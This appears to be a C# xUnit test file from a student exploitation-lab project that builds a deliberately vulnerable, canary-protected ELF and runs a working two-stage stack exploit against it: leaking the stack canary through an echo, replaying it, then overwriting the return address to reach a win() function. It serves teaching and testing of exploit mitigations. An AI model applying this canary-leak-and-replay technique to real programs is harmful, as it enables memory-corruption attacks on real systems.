// BreakBox. Written by Max-Anton Horvat. Complex Software Systems (S6).
// Signature 0x4D414836 = "MAH6" in ASCII (my initials + semester 6). I wrote this.

using System.Diagnostics;
using System.Text;
using Xunit;
using BreakBox.Forge;

namespace BreakBox.Forge.Tests;

// The honest proof of Phase 2: with a stack canary armed, a straight ret2win now DIES in
// __stack_chk_fail, and the only way through is the conversation the design calls for: leak the canary,
// replay it so it stays intact, THEN overwrite the return address. This compiles a real canaried ELF and
// carries out that exact two-stage exploit. Linux + gcc + binutils only, so it skips elsewhere.
public class CanaryLeakIntegrationTests
{
    private static bool NativeHostReady() =>
        OperatingSystem.IsLinux() && NativeTools.Available("gcc", "nm", "objdump");

    [SkippableFact]
    [Trait("native", "gcc")]
    public void A_straight_ret2win_is_killed_by_the_canary()
    {
        Skip.IfNot(NativeHostReady(), "needs a Linux host with gcc + nm + objdump");
        using var work = new TempDir();

        var t = new TargetForge(new GccCompiler()).Build("seed-canary", work.Root, Mitigation.Canary);

        // the Phase 1 payload: fill to the return address and overwrite it with &win, canary ignored.
        var naive = new byte[t.ReturnOffset + 8];
        Array.Fill(naive, (byte)'A', 0, t.ReturnOffset);
        BitConverter.GetBytes(t.WinAddress).CopyTo(naive, t.ReturnOffset);

        var (output, exitCode) = RunOnce(t.ElfPath, naive);
        Assert.DoesNotContain(t.Flag, output);     // the canary caught the smash, win() never ran
        Assert.NotEqual(0, exitCode);              // __stack_chk_fail aborts the process (SIGABRT)
    }

    [SkippableFact]
    [Trait("native", "gcc")]
    public void Leaking_the_canary_then_replaying_it_reaches_win()
    {
        Skip.IfNot(NativeHostReady(), "needs a Linux host with gcc + nm + objdump");
        using var work = new TempDir();

        var t = new TargetForge(new GccCompiler()).Build("seed-canary", work.Root, Mitigation.Canary);
        Assert.NotNull(t.CanaryOffset);

        // The canary is random per run and ~3% of the time a leaked byte is null and truncates the echo,
        // so a real exploit retries against a fresh process. A handful of attempts is plenty.
        var won = false;
        for (var attempt = 0; attempt < 12 && !won; attempt++)
            won = LeakReplayWin(t);

        Assert.True(won, "the leak-and-replay exploit should reach win() and print the flag");
    }

    // The two-stage conversation: clobber the canary's null byte so the echo spills the 7 secret bytes,
    // rebuild the canary (its low byte is always 0x00), then overflow for real with the canary in place.
    private static bool LeakReplayWin(ForgedTarget t)
    {
        var c = t.CanaryOffset!.Value;
        using var p = Start(t.ElfPath);
        var stdin = p.StandardInput.BaseStream;
        var stdout = p.StandardOutput.BaseStream;

        var stage1 = new byte[c + 1];
        Array.Fill(stage1, (byte)'A');
        stage1[c] = (byte)'B';                       // overwrite the canary's 0x00 LSB so %s keeps going
        stdin.Write(stage1); stdin.Flush();

        var echo = ReadN(stdout, c + 8, 2000);
        if (echo.Length < c + 8)
            return false;                            // a null truncated the leak; try a fresh process

        var canary = new byte[8];                    // canary[0] stays 0x00
        Array.Copy(echo, c + 1, canary, 1, 7);

        var stage2 = new byte[t.ReturnOffset + 8];
        Array.Fill(stage2, (byte)'A', 0, c);
        canary.CopyTo(stage2, c);                    // replay the real canary so the check passes
        Array.Fill(stage2, (byte)'B', c + 8, t.ReturnOffset - (c + 8));   // over the saved frame pointer
        BitConverter.GetBytes(t.WinAddress).CopyTo(stage2, t.ReturnOffset);
        stdin.Write(stage2); stdin.Flush(); stdin.Close();

        var rest = ReadAll(stdout, 2000);
        var all = new byte[echo.Length + rest.Length];
        echo.CopyTo(all, 0);
        rest.CopyTo(all, echo.Length);
        p.WaitForExit(2000);
        return Encoding.ASCII.GetString(all).Contains(t.Flag, StringComparison.Ordinal);
    }

    private static Process Start(string exePath)
    {
        var p = new Process
        {
            StartInfo = new ProcessStartInfo(exePath)
            {
                RedirectStandardInput = true,
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
            },
        };
        p.Start();
        return p;
    }

    private static (string Output, int ExitCode) RunOnce(string exePath, byte[] stdin)
    {
        using var p = Start(exePath);
        using (var input = p.StandardInput.BaseStream)
            input.Write(stdin, 0, stdin.Length);
        var output = p.StandardOutput.ReadToEnd();
        p.WaitForExit(2000);
        return (output, p.ExitCode);
    }

    // Read up to n bytes, giving up after the timeout (the target has flushed and is blocked on its next
    // read, so the leak bytes are already waiting).
    private static byte[] ReadN(Stream s, int n, int timeoutMs)
    {
        var buf = new byte[n];
        var got = 0;
        var deadline = Environment.TickCount64 + timeoutMs;
        while (got < n)
        {
            var remaining = (int)(deadline - Environment.TickCount64);
            if (remaining <= 0) break;
            using var cts = new CancellationTokenSource(remaining);
            int r;
            try { r = s.ReadAsync(buf.AsMemory(got, n - got), cts.Token).AsTask().GetAwaiter().GetResult(); }
            catch (OperationCanceledException) { break; }
            if (r == 0) break;
            got += r;
        }
        if (got == n) return buf;
        var trimmed = new byte[got];
        Array.Copy(buf, trimmed, got);
        return trimmed;
    }

    private static byte[] ReadAll(Stream s, int timeoutMs)
    {
        using var ms = new MemoryStream();
        var chunk = new byte[256];
        var deadline = Environment.TickCount64 + timeoutMs;
        while (true)
        {
            var remaining = (int)(deadline - Environment.TickCount64);
            if (remaining <= 0) break;
            using var cts = new CancellationTokenSource(remaining);
            int r;
            try { r = s.ReadAsync(chunk, cts.Token).AsTask().GetAwaiter().GetResult(); }
            catch (OperationCanceledException) { break; }
            if (r == 0) break;
            ms.Write(chunk, 0, r);
        }
        return ms.ToArray();
    }
}
